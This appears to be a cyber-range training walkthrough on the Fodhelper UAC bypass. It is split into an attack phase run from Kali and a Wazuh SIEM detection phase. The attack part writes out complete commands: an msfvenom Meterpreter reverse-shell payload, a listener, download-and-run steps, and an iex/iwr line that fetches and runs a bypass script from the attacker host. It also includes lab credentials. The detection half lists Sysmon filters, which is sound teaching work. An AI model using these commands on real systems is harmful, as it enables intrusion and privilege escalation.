## **INTRODUCTION**

In this scenario, we will cover how to exploit and detect Abuse Elevation Control Mechanism [T1548], focused on the sub-technique of Bypass User Access Control [T1548.002] as our target in this scenario is a Windows system. The scenario is laid out in a format where you perform the attacks and look for the logs in the SIEM.

> Adversaries may bypass UAC mechanisms to elevate process privileges on system. Windows User Account Control (UAC) allows a program to elevate its privileges (tracked as integrity levels ranging from low to high) to perform a task under administrator-level permissions, possibly by prompting the user for confirmation. The impact to the user ranges from denying the operation under high enforcement to allowing the user to perform the action if they are in the local administrators group and click through the prompt or allowing them to enter an administrator password to complete the action
> 
> Source_:_[_https://attack.mitre.org/techniques/T1548/_](https://attack.mitre.org/techniques/T1548/)

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM to receive reverse connections.

Browser-based access is provided via the web service for GUI and SSH service for webshell.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Kali|192.168.10.115|rangeadmin|password_CR1|
|Wazuh/ELK|192.168.125.50|||

For VPN access steps, see the Rules section.

## **Accessing the SIEM (Security Event Logs)**

In this scenario, we shall be using Wazuh as a Security Information and Event Management (SIEM) utility and focusing on the Windows Event logs primarily to detect the attacks laid out from the Security Events logs.

Open the Kibana Service on the SIEM and click on the menu icon as shown below:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/f5fe2aaf_wazuh01.png)

Click on Wazuh as shown below:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/6eefdb2f_wazuh02.png)

Once the dashboard loads, click on the arrow as shown below to display the Wazuh modules:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/4e5bf2a5_wazuh03.png)

Click on Security Events:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/fa203176_wazuh04.png)

On the Security Events dashboard, click on Events:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/add1f4b6_wazuh05.png)

We should be able to access the Event logs for our detection phase of each attack.

![](https://cdn.cyberranges.com/public/user/67616ab1a3907f65136f4525/a24a8038_events.png)

Since we shall be doing the attacks and looking for the logs immediately after execution, we can reduce the period to 15 minutes to lessen the number of logs. Click on the time range:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/851cea3c_wazuh07.png)

Change the period to 15 Minutes and click on Update:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/f8aec6cc_wazuh08.png)

We are now ready to proceed with the attacks.

### Attack

In this scenario, we will be using Metasploit as the Command and Control (C2) which the target is connecting to. For this, we will need to generate payloads, host them, and set up a listener to where the executed payload will connect.

Access the Kali Machine via RDP, open the terminal, and type the following command to generate the payload:

```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.10.115 LPORT=4444 EXITFUNC=thread -f exe -o payload.exe
```

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/a325121f_target-01.png)

Now we can use the Simple HTTP Server module within Python to host the payload binary that we will transfer to our target (DC01). In the same directory where the **payload.exe** binary was generated, execute the following commands:

```
ls
python3 -m http.server 80
```

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/da196797_target-02.png)

We now need to set up the listener to where the target will communicate upon execution of the payload. In a new terminal session, execute the following command:

```
msfconsole -qx "use exploit/multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set LHOST 192.168.10.115; set LPORT 4444; set EXITFUNC thread; set EXITONSESSION false; exploit -j"
```

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/f6820aa0_target-03.png)

Now that we have developed all the necessary resources to attack our target we can move over to the target and execute the payload. We can use the inbuilt remote desktop utility on the Kali machine to connect to the target and execute our payload. Use the following command to establish the RDP connection:

```
xfreerdp /u:acme\\rangeadmin /p:password_CR1 /w:1100 /h:768 /v:192.168.125.25
```

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/8666500c_target-04.png)

If asked to trust the certificate type 'Y' and hit Enter on the keyboard as shown above.

Once we have access to the target, start a PowerShell session, and use the **curl** utility to download the payload and execute it. Run the following commands in the PowerShell terminal:

```
curl http://192.168.10.115/payload.exe -OutFile C:\Users\Public\payload.exe
C:\Users\Public\payload.exe
```

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/7a06631c_target-05.png)

Back on the Kali machine, in the terminal we started the listener on, we can see that a new connection has been established:

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/164370b4_target-06.png)

Let's interact with this Meterpreter session and discover what kind of privileges we have currently. Run the following commands to see the sessions and interact with it:

```
sessions
sessions -i 1
```

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/32332310_target-07.png)

We can validate the user that we have a connection as and the privileges of the current session by running the following commands:

```
getuid
getprivs
```

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/68232ea0_target-08.png)

We can see that we do not have many privileges in the session yet we are running as a user that seems to be an administrator. We can validate that the user is part of the **Administrators** group by loading the PowerShell modules in the current meterpreter session and running the following commands.

```
load powershell
powershell_shell
net localgroup Administrators
```

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/596d7833_target-09.png)

From the output, we can see that the **rangeadmin** user is part of the **Administrators** group yet the session we got on Metasploit is running in low/medium integrity. This is where we can leverage a Windows User Access Control bypass technique to get a new session with high privileges.

From the same Powershell session we established via Meterpreter, we can use the Invoke-Expression technique to load the UAC Bypass PowerShell script that leverages the well-known Fodhelper UAC bypass technique to execute our **payload.exe** binary. Execute the following command:

```
iex (iwr -useb http://192.168.10.115/FodhelperUACBypass.ps1)
FodhelperUACBypass -program "C:\Users\Public\payload.exe"
```

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/f9af5093_target-10.png)

We can see that we have received a new Meterpreter session.

Just like before we can list the session and interact with the new Meterpreter session. We first need to exit out of the PowerShell shell and background the first Meterpreter session. To exit out of the PowerShell session use 'CTRL+C' on the keyboard to exit the session then use the background command:

```
bg
```

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/7d3c3e14_target-11.png)

Now we can list the sessions using the following command:

```
sessions
```

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/1f8a74be_target-12.png)

We can see two sessions running from the same target as the rangeadmin user. Run the following command to interact with the newly established session:

```
sessions -i 2
```

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/3cf9fc6a_target-13.png)

Let's check our privileges using the following commands:

```
getuid
getprivs
```

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/b08badf2_target-14.png)

We can see that we now have a session running in a high-privilege context.

### Detection

We can monitor executed commands, created processes, and Windows key registry modifications to detect UAC Bypass techniques. In our case, we used the Fodhelper UAC Bypass technique to start digging into the Security Events logs on Wazuh.

We can start with filtering for processes and commands executed on the system by using the following filter:

```
data.win.system.eventID: "1"
```

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/77b33e15_victim-01.png)

We can add the **data.win.eventdata.image** and **data.win.eventdata.commandLine** fields to be able to see the process and the command that it may have executed:

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/f9f6f043_victim-02.png)

We can see that fodhelper.exe is used to execute payload.exe

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/a4a9e2c4_victim-03.png)

We can further filter down for fodhelper using the following filter:

```
data.win.system.eventID: "1" and data.win.eventdata.parentImage: *fodhelper*
```

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/0348a0d5_victim-04.png)

We should get one hit for this result:

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/096ce342_victim-05.png)

> NOTE: Since we used the fodhelper bypass technique we filtered for the LOLBin. We need to be aware of the other techniques when we are developing our detection engineering.

We can also filter for Windows Registry Key Modification using the following filter:

```
data.win.system.eventID: "12" or data.win.system.eventID: "13" or data.win.system.eventID: "14"
```

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/9c1c54f2_victim-06.png)

We can add the **data.win.eventdata.image** and **data.win.eventdata.targetObject** to see the process that is setting the value of the registry which will result in an entry that looks like this:

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/b9d0e2dc_victim-07.png)

We can look at the **data.win.system.message** to see the full entry of the log:

![](https://cdn.cyberranges.com//public/user/67a077fc66886647920cf7d3/00aaee82_victim-08.png)

## **CONCLUSION**

This concludes this scenario, which examines how attackers Abuse Elevation Control Mechanism by leveraging UAC Bypass techniques to escalate privileges and how one can detect them.